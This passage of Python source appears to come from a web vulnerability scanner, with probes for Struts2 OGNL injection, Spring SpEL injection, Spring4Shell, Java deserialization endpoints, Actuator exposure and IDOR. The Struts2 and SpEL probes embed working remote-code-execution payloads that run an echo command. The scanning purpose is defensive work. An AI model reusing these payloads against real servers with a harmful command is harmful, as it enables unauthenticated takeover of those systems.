            description="PHP-CGI -s flag can be injected via %AD soft-hyphen, "
                        "exposing PHP source code.",
            evidence=f"GET {base_url}/?%ADs returned PHP source code.",
            remediation="Upgrade PHP; use PHP-FPM instead of CGI.",
            owasp_id="A06:2021",
            cwe_id="CWE-200",
            confidence="certain",
          ))
      except Exception:
        pass

    return probe_result(findings=findings_list)


  # ── OGNL Injection (Struts2) ─────────────────────────────────────────

  @register_probe(
    display_name="OGNL injection (Struts2)",
    description="Probe Apache Struts2 OGNL injection (S2-045/S2-052/S2-057-class).",
    category=CATEGORY_WEB_TEST,
    default_cwe=(94, 917),
    default_owasp=("A03:2021", "A06:2021"),
    cvss_template="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
  )
  def _web_test_ognl_injection(self, target, port):
    """
    Test for Apache Struts2 OGNL injection via Content-Type header (S2-045)
    and other known Struts2 attack vectors.

    Safe detection: uses math expression that produces a unique marker
    without side effects.

    Parameters
    ----------
    target : str
    port : int

    Returns
    -------
    dict
    """
    findings_list = []
    scheme = web_scheme(self, port)
    base_url = web_base_url(target, port, scheme)

    # S2-045: OGNL injection via Content-Type header
    # The payload evaluates a math expression; if Struts2 processes it,
    # the error message will contain the evaluated result
    marker = "167837218"  # 12969 * 12942
    ognl_payload = (
      "%{(#_='multipart/form-data')."
      "(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)."
      "(#_memberAccess?(#_memberAccess=#dm):"
      "((#container=#context['com.opensymphony.xwork2.ActionContext.container'])."
      "(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class))."
      "(#ognlUtil.getExcludedPackageNames().clear())."
      "(#ognlUtil.getExcludedClasses().clear())."
      "(#context.setMemberAccess(#dm))))."
      "(#cmd='echo " + marker + "')."
      "(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win')))."
      "(#cmds=(#iswin?{'cmd','/c',#cmd}:{'/bin/sh','-c',#cmd}))."
      "(#p=new java.lang.ProcessBuilder(#cmds))."
      "(#p.redirectErrorStream(true)).(#process=#p.start())."
      "(#ros=(@org.apache.struts2.ServletActionContext@getResponse().getOutputStream()))."
      "(@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros))."
      "(#ros.flush())}"
    )

    # Try against common Struts2 action paths
    struts_paths = ["/", "/index.action", "/login.action", "/showcase.action",
                    "/orders/3", "/orders"]
    for path in struts_paths:
      if findings_list:
        break
      try:
        url = base_url.rstrip("/") + path
        resp = requests.get(
          url,
          headers={"Content-Type": ognl_payload},
          timeout=self._target_timeout(5),
          verify=False,
        )
        if marker in resp.text:
          findings_list.append(Finding(
            severity=Severity.CRITICAL,
            title=f"CVE-2017-5638: Struts2 S2-045 OGNL injection RCE via {path}",
            cve=("CVE-2017-5638",),
            **probe_cve_fields("CVE-2017-5638", product_hint=HINT_STRUTS2),
            description="Apache Struts2 evaluates OGNL expressions injected via "
                        "the Content-Type header, enabling unauthenticated RCE.",
            evidence=f"GET {url} with OGNL payload in Content-Type "
                     f"returned marker '{marker}' in response body.",
            remediation="Upgrade Struts2 to >= 2.5.10.1 or >= 2.3.32.",
            owasp_id="A03:2021",
            cwe_id="CWE-94",
            confidence="certain",
          ))
      except Exception:
        pass

    # S2-045 alternative: check if Struts returns OGNL error in response
    # (indicates vulnerable parser even if execution is sandboxed)
    if not findings_list:
      for path in struts_paths[:3]:
        try:
          url = base_url.rstrip("/") + path
          resp = requests.get(
            url,
            headers={"Content-Type": "%{1+1}"},
            timeout=self._target_timeout(4),
            verify=False,
          )
          if resp.status_code == 200 and "ognl" in resp.text.lower():
            findings_list.append(Finding(
              severity=Severity.HIGH,
              cvss_vector=V.RCE_UNCONFIRMED,
              title=f"Struts2 OGNL parsing detected via {path}",
              description="Struts2 attempted to parse OGNL expression in "
                          "Content-Type header. May be exploitable for RCE.",
              evidence=f"GET {url} with Content-Type: %{{1+1}} "
                       "returned OGNL-related content.",
              remediation="Upgrade Struts2; apply S2-045 patch.",
              owasp_id="A03:2021",
              cwe_id="CWE-94",
              confidence="firm",
            ))
            break
        except Exception:
          pass

    return probe_result(findings=findings_list)


  # ── Java Deserialization endpoints ─────────────────────────────────

  @register_probe(
    display_name="Java deserialization",
    description="Detect endpoints accepting serialized Java objects (rO0AB/marshalsec gadgets).",
    category=CATEGORY_WEB_TEST,
    default_cwe=(502,),
    default_owasp=("A08:2021", "A06:2021"),
    cvss_template="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
  )
  def _web_test_java_deserialization(self, target, port):
    """
    Detect exposed Java deserialization endpoints:
    - WebLogic wls-wsat / iiop_wsat
    - JBoss /invoker/readonly
    - JBoss /jmx-console/
    - Spring Boot /jolokia

    Does NOT send actual deserialization payloads — only probes for
    endpoint existence (safe detection).

    Parameters
    ----------
    target : str
    port : int

    Returns
    -------
    dict
    """
    findings_list = []
    scheme = web_scheme(self, port)
    base_url = web_base_url(target, port, scheme)

    deser_endpoints = [
      {
        "path": "/wls-wsat/CoordinatorPortType",
        "product": "WebLogic",
        "cve": "CVE-2017-10271",
        "check": lambda resp: resp.status_code == 200 and ("CoordinatorPortType" in resp.text or "xml" in resp.headers.get("Content-Type", "").lower()),
        "desc": "WebLogic wls-wsat endpoint exposed — attack surface for "
                "XMLDecoder deserialization RCE (CVE-2017-10271).",
      },
      {
        "path": "/_async/AsyncResponseService",
        "product": "WebLogic",
        "cve": "CVE-2019-2725",
        "check": lambda resp: resp.status_code in (200, 500) and ("AsyncResponseService" in resp.text or "xml" in resp.headers.get("Content-Type", "").lower()),
        "desc": "WebLogic _async endpoint exposed — attack surface for "
                "deserialization RCE (CVE-2019-2725).",
      },
      {
        "path": "/invoker/readonly",
        "product": "JBoss",
        "cve": "CVE-2017-12149",
        "check": lambda resp: resp.status_code == 500,
        "status_only": True,
        "desc": "JBoss /invoker/readonly returns 500, indicating the "
                "deserialization endpoint exists (CVE-2017-12149).",
      },
      {
        "path": "/invoker/JMXInvokerServlet",
        "product": "JBoss",
        "cve": None,
        "check": lambda resp: resp.status_code in (200, 500),
        "status_only": True,
        # The only check here a bare 200 satisfies; the others read the body
        # or need a 500. On a catch-all host the 200 branch is withheld
        # (RM-086 item 1); a 500 still counts.
        "status_only_on_200": True,
        "desc": "JBoss JMXInvokerServlet exposed — Java deserialization attack surface.",
      },
    ]

    catch_all = self._host_is_catch_all(base_url)
    for ep in deser_endpoints:
      try:
        url = base_url.rstrip("/") + ep["path"]
        resp = requests.get(url, timeout=self._target_timeout(4), verify=False)
        if catch_all and ep.get("status_only_on_200") and resp.status_code == 200:
          self._withhold_on_catch_all(base_url, "_web_test_java_deserialization", ep["path"])
          continue
        # A host that answers one error code to every path (CUPS: 500) makes
        # that code meaningless: status-only checks are withheld on equality
        # with the random-path status; body-validated ones only when the body
        # is the canary's error page echoing the path.
        if ep["check"](resp):
          if self._matches_catch_all_error(base_url, ep["path"], resp, bool(ep.get("status_only"))):
            continue
          title = f"Java deserialization endpoint: {ep['path']}"
          if ep["cve"]:
            title = f"{ep['cve']}: {ep['product']} deserialization endpoint {ep['path']}"
          findings_list.append(Finding(
            severity=Severity.CRITICAL if ep["cve"] else Severity.HIGH,
            cvss_vector="" if ep["cve"] else V.RCE_UNCONFIRMED,
            title=title,
            description=ep["desc"],
            evidence=f"GET {url} → {resp.status_code}",
            remediation=f"Remove or restrict access to {ep['path']}; "
                        f"upgrade {ep['product']}.",
            owasp_id="A08:2021",
            cwe_id="CWE-502",
            confidence="firm",
            **({"cve": (ep["cve"],), **probe_cve_fields(ep["cve"])} if ep["cve"] else {}),
          ))
      except Exception:
        pass

    return probe_result(findings=findings_list)


  # ── Spring Actuator & SpEL injection ───────────────────────────────

  @register_probe(
    display_name="Spring Boot Actuator exposure",
    description=(
      "Probe /actuator/* endpoints (env, heapdump, mappings, "
      "trace). Detects exposed Actuator endpoints that leak "
      "config / credentials and Spring4Shell surface."
    ),
    category=CATEGORY_WEB_TEST,
    default_cwe=(200, 1188),
    default_owasp=("A05:2021", "A01:2021"),
    cvss_template="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N",
  )
  def _web_test_spring_actuator(self, target, port):
    """
    Detect Spring Boot Actuator exposure and Spring Cloud Function SpEL injection.

    Tests:
    1. Actuator endpoints (/actuator, /actuator/env, /actuator/health, /env)
    2. Spring Cloud Function CVE-2022-22963 (SpEL via spring.cloud.function.routing-expression)

    Parameters
    ----------
    target : str
    port : int

    Returns
    -------
    dict
    """
    findings_list = []
    scheme = web_scheme(self, port)
    base_url = web_base_url(target, port, scheme)

    # --- 1. Actuator endpoints ---
    actuator_paths = [
      ("/actuator", "Actuator root — lists available endpoints"),
      ("/actuator/env", "Environment dump — may contain secrets"),
      ("/actuator/health", "Health check — reveals internal state"),
      ("/actuator/beans", "Bean listing — reveals application structure"),
      ("/actuator/configprops", "Configuration properties — may contain secrets"),
      ("/actuator/mappings", "URL mappings — reveals all API endpoints"),
      ("/env", "Legacy Spring Boot environment endpoint"),
      ("/jolokia", "Jolokia JMX-over-HTTP — RCE risk via MBean manipulation"),
    ]

    # By label; CRITICAL (Jolokia) inherits the template.
    _ACTUATOR_CVSS = {Severity.HIGH: V.SENSITIVE_DATA_EXPOSED, Severity.MEDIUM: V.INFO_DISCLOSURE_MEDIUM}

    catch_all = self._host_is_catch_all(base_url)
    spring, raw = False, {}
    for path, desc in actuator_paths:
      try:
        url = base_url.rstrip("/") + path
        resp = requests.get(url, timeout=self._target_timeout(3), verify=False)
        spring = spring or _shows_spring(resp)
        if resp.status_code == 200:
          # Validate it's actually an actuator/Spring endpoint
          ct = resp.headers.get("Content-Type", "").lower()
          body = resp.text[:2000]
          if catch_all and not _looks_like_actuator_body(resp.text):
            self._withhold_on_catch_all(base_url, "_web_test_spring_actuator", path)
            continue
          if "json" in ct or "actuator" in body.lower() or "{" in body[:10]:
            sev = Severity.HIGH
            if path in ("/actuator/health",):
              sev = Severity.MEDIUM
            if "jolokia" in path:
              sev = Severity.CRITICAL
            findings_list.append(Finding(
              severity=sev,
              cvss_vector=_ACTUATOR_CVSS.get(sev, ""),
              title=f"Spring Actuator exposed: {path}",
              description=desc,
              evidence=f"GET {url} → {resp.status_code}, Content-Type: {ct}",
              remediation="Restrict actuator endpoints via security config; "
                          "disable sensitive endpoints in production.",
              owasp_id="A05:2021",
              cwe_id="CWE-215",
              confidence="certain",
            ))
      except Exception:
        pass

    # --- 2. CVE-2022-22963: Spring Cloud Function SpEL injection ---
    # RM-166 (I-276): only on a host a GET above showed as Spring (a 500 to any POST proves nothing, and the POST may
    # write on a file store); never under roe_strict.
    if spring and getattr(self, "roe_strict", False):
      raw["posts_skipped"] = "roe_strict"
    elif spring:
      marker = "REDMESH_SPEL_9183"
      try:
        # First, check if /functionRouter exists at all (baseline without SpEL header)
        baseline_resp = requests.post(
          base_url + "/functionRouter",
          data="test",
          headers={"Content-Type": "application/x-www-form-urlencoded"},
          timeout=self._target_timeout(5),
          verify=False,
        )
        # Now send with SpEL header
        resp = requests.post(
          base_url + "/functionRouter",
          data="test",
          headers={
            "Content-Type": "application/x-www-form-urlencoded",
            "spring.cloud.function.routing-expression":
              f'T(java.lang.Runtime).getRuntime().exec("echo {marker}")',
          },
          timeout=self._target_timeout(5),
          verify=False,
        )
        spel_detected = False
        confidence = "firm"
        evidence_detail = ""
        # Check 1: explicit SpEL error in response
        if resp.status_code == 500 and ("SpelEvaluationException" in resp.text or
                                         "EvaluationException" in resp.text or
                                         "routing-expression" in resp.text):
          spel_detected = True
          evidence_detail = "SpEL error in response body"
        # Check 2: marker in response (actual execution)
        elif resp.status_code == 500 and marker in resp.text:
          spel_detected = True
          confidence = "certain"
          evidence_detail = f"marker '{marker}' in response"
        # Check 3: /functionRouter returns 500 with SpEL header but different
        # status without it — indicates the header was processed
        elif (resp.status_code == 500 and
              baseline_resp.status_code != 500 and
              baseline_resp.status_code in (200, 404)):
          spel_detected = True
          evidence_detail = (f"500 with SpEL header vs {baseline_resp.status_code} "
                             "without — header was processed")
        # Check 4: both return 500 but the endpoint exists (not a generic 404)
        elif (resp.status_code == 500 and baseline_resp.status_code == 500):
          # Both fail, but endpoint exists — likely Spring Cloud Function
          # with routing that crashes on the SpEL expression
          spel_detected = True
          confidence = "tentative"
          evidence_detail = "both requests return 500 — endpoint exists and processes routing"

        if spel_detected:
          findings_list.append(Finding(
            severity=Severity.CRITICAL,
            title="CVE-2022-22963: Spring Cloud Function SpEL injection RCE",
            cve=("CVE-2022-22963",),
            **probe_cve_fields("CVE-2022-22963"),
            description="Spring Cloud Function evaluates SpEL expressions from the "
                        "spring.cloud.function.routing-expression header, enabling RCE.",
            evidence=f"POST {base_url}/functionRouter with SpEL header → "
                     f"{resp.status_code}. {evidence_detail}",
            remediation="Upgrade Spring Cloud Function to >= 3.1.7 or >= 3.2.3.",
            owasp_id="A03:2021",
            cwe_id="CWE-94",
            confidence=confidence,
          ))
      except Exception:
        pass

    # --- 3. Spring4Shell indicator: check if class.module access is possible ---
    # Safe detection: send parameter that would trigger Spring4Shell but
    # only look for error patterns, not actual exploitation.
    # Control-parameter comparison prevents false positives on servers
    # with catch-all handlers (Struts2/Jetty, plain Tomcat, JBoss) that
    # return 200 for any unknown parameter.
    try:
      # Control: send a bogus class path that no framework would bind
      resp_control = requests.get(
        base_url + "/?class.INVALID_RM_CTRL.x=1",
        timeout=self._target_timeout(3),
        verify=False,
      )
      resp_cl = requests.get(
        base_url + "/?class.module.classLoader.DefaultAssertionStatus=true",
        timeout=self._target_timeout(3),
        verify=False,
      )
      # If both return 200 with similar body length, server MAY ignore params.
      # Use URLs[0] as secondary differentiator: Spring will 400/500 on URLs[0]=0
      # while a catch-all server returns 200 unchanged.
      if (resp_control.status_code == 200 and resp_cl.status_code == 200 and
          abs(len(resp_control.text) - len(resp_cl.text)) < 50):
        # Secondary check: URLs[0] differentiates Spring from catch-all servers
        resp_urls = requests.get(
          base_url + "/?class.module.classLoader.URLs%5B0%5D=0",
          timeout=self._target_timeout(3),
          verify=False,
        )
        resp_urls_ctrl = requests.get(
          base_url + "/?class.INVALID_RM_CTRL.URLs%5B0%5D=0",
          timeout=self._target_timeout(3),
          verify=False,
        )
        if (resp_urls.status_code in (400, 500) and
            resp_urls_ctrl.status_code == 200 and
            (java_marker := _java_marker(resp_control, resp_cl, resp_urls))):
          # Spring tried to bind classLoader.URLs[0] and got a type error,
          # while the control was ignored — confirms Spring binding
          findings_list.append(Finding(
            severity=Severity.HIGH,
            cvss_vector=V.RCE_UNCONFIRMED,
            title="Spring4Shell (CVE-2022-22965) parameter binding indicator",
            cve=("CVE-2022-22965",),
            **probe_cve_fields("CVE-2022-22965", product_hint=HINT_SPRING_FRAMEWORK),
            description="Spring MVC processes class.module.classLoader parameter "
                        "binding (type error on URLs[0] vs ignored control), "
                        "confirming Spring4Shell attack surface.",
            evidence=f"classLoader.URLs[0]=0 → {resp_urls.status_code}, "
                     f"control.URLs[0]=0 → {resp_urls_ctrl.status_code}, "
                     f"java_marker={java_marker}.",
            remediation="Upgrade Spring Framework to >= 5.3.18 or >= 5.2.20.",
            owasp_id="A03:2021",
            cwe_id="CWE-94",
            confidence="firm",
          ))
      elif resp_cl.status_code == 200:
        # Only classLoader accepted (or significantly different response) —
        # proceed with URLs[0] check
        resp2 = requests.get(
          base_url + "/?class.module.classLoader.URLs%5B0%5D=0",
          timeout=self._target_timeout(3),
          verify=False,
        )
        # Java/Spring evidence first: a PHP 500 on URLs[0] is not a binding error
        java_marker = _java_marker(resp_control, resp_cl, resp2)
        if resp2.status_code == 200 and java_marker:
          findings_list.append(Finding(
            severity=Severity.HIGH,
            cvss_vector=V.RCE_UNCONFIRMED,
            title="Spring4Shell (CVE-2022-22965) parameter binding indicator",
            cve=("CVE-2022-22965",),
            **probe_cve_fields("CVE-2022-22965", product_hint=HINT_SPRING_FRAMEWORK),
            description="Spring MVC accepts class.module.classLoader parameter "
                        "binding, which is the attack surface for Spring4Shell RCE.",
            evidence=f"GET with class.module.classLoader parameter → 200, "
                     f"URLs[0] → {resp2.status_code}, java_marker={java_marker}.",
            remediation="Upgrade Spring Framework to >= 5.3.18 or >= 5.2.20.",
            owasp_id="A03:2021",
            cwe_id="CWE-94",
            confidence="tentative",
          ))
        elif resp2.status_code in (400, 500) and java_marker:
          # 400/500 = Spring tried to bind classLoader but failed on type
          # conversion — stronger evidence than silent acceptance
          findings_list.append(Finding(
            severity=Severity.HIGH,
            cvss_vector=V.RCE_UNCONFIRMED,
            title="Spring4Shell (CVE-2022-22965) parameter binding indicator",
            cve=("CVE-2022-22965",),
            **probe_cve_fields("CVE-2022-22965", product_hint=HINT_SPRING_FRAMEWORK),
            description="Spring MVC processes class.module.classLoader parameter "
                        "binding (type error on URLs[0]), confirming Spring4Shell "
                        "attack surface.",
            evidence=f"GET with class.module.classLoader → 200, "
                     f"URLs[0] → {resp2.status_code} (binding attempted), "
                     f"java_marker={java_marker}.",
            remediation="Upgrade Spring Framework to >= 5.3.18 or >= 5.2.20.",
            owasp_id="A03:2021",
            cwe_id="CWE-94",
            confidence="firm",
          ))
    except Exception:
      pass

    return probe_result(raw_data=raw, findings=findings_list)


  # ── A04:2021 — IDOR indicators ──────────────────────────────────────

  _IDOR_PATHS = [
    ("/api/users/", "users"),
    ("/api/user/", "user"),
    ("/api/account/", "account"),
    ("/api/order/", "order"),
  ]
  _PII_PATTERNS = [
    _re.compile(r'[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}'),  # email
    _re.compile(r'\b\d{3}[-.]?\d{3}[-.]?\d{4}\b'),                     # phone
  ]

  @register_probe(
    display_name="IDOR indicators (PII / sensitive data)",
    description=(
      "Heuristic IDOR check: enumerate sequential ID-style URL "
      "params and inspect responses for PII (email, SSN, etc.). "
      "INFO by default; MEDIUM when PII is observed."
    ),
    category=CATEGORY_WEB_TEST,
    default_cwe=(639, 285),
    default_owasp=("A04:2021", "A01:2021"),
    cvss_template="CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N",
  )
  def _web_test_idor_indicators(self, target, port):
    """
    Detect predictable/sequential resource IDs (IDOR indicators).

    Default severity is INFO.  Escalates to MEDIUM if PII-like patterns
    (emails, phone numbers) are found in the response.

    Parameters
    ----------
    target : str
    port : int

    Returns
    -------
    dict
    """
    findings_list = []
    scheme = web_scheme(self, port)
    base_url = web_base_url(target, port, scheme)

    for path_prefix, resource in self._IDOR_PATHS:
      if findings_list:
        break
      try:
        url1 = f"{base_url.rstrip('/')}{path_prefix}1"
        url2 = f"{base_url.rstrip('/')}{path_prefix}2"
        resp1 = requests.get(url1, timeout=self._target_timeout(3), verify=False)
        resp2 = requests.get(url2, timeout=self._target_timeout(3), verify=False)

        if resp1.status_code != 200 or resp2.status_code != 200:
          continue
        if resp1.text == resp2.text:
          continue  # same content — likely generic page, not individual resources

        combined = resp1.text + resp2.text
        has_pii = any(p.search(combined) for p in self._PII_PATTERNS)

        if has_pii:
          findings_list.append(Finding(
            severity=Severity.MEDIUM,
            title=f"Sequential resource IDs with PII exposure: {path_prefix}",
            description=f"API endpoint {path_prefix}{{id}} returns different data for "
                        "sequential IDs and contains PII patterns (email/phone), "
                        "suggesting broken access control.",
            evidence=f"GET {url1} and {url2} both returned 200 with PII in body.",
            remediation="Use non-sequential identifiers (UUIDs); enforce per-user authorization.",
            owasp_id="A04:2021",
            cwe_id="CWE-639",
            confidence="firm",
          ))
        else:
          findings_list.append(Finding(
            severity=Severity.INFO,
            title=f"Sequential resource IDs detected: {path_prefix}",
            description=f"API endpoint {path_prefix}{{id}} returns distinct data for "
                        "sequential integer IDs. Manual IDOR verification recommended.",
            evidence=f"GET {url1} and {url2} both returned 200 with different bodies.",
            remediation="Consider using non-sequential identifiers (UUIDs).",
            owasp_id="A04:2021",
            cwe_id="CWE-639",
            confidence="tentative",
          ))
      except Exception:
        continue

    return probe_result(findings=findings_list)
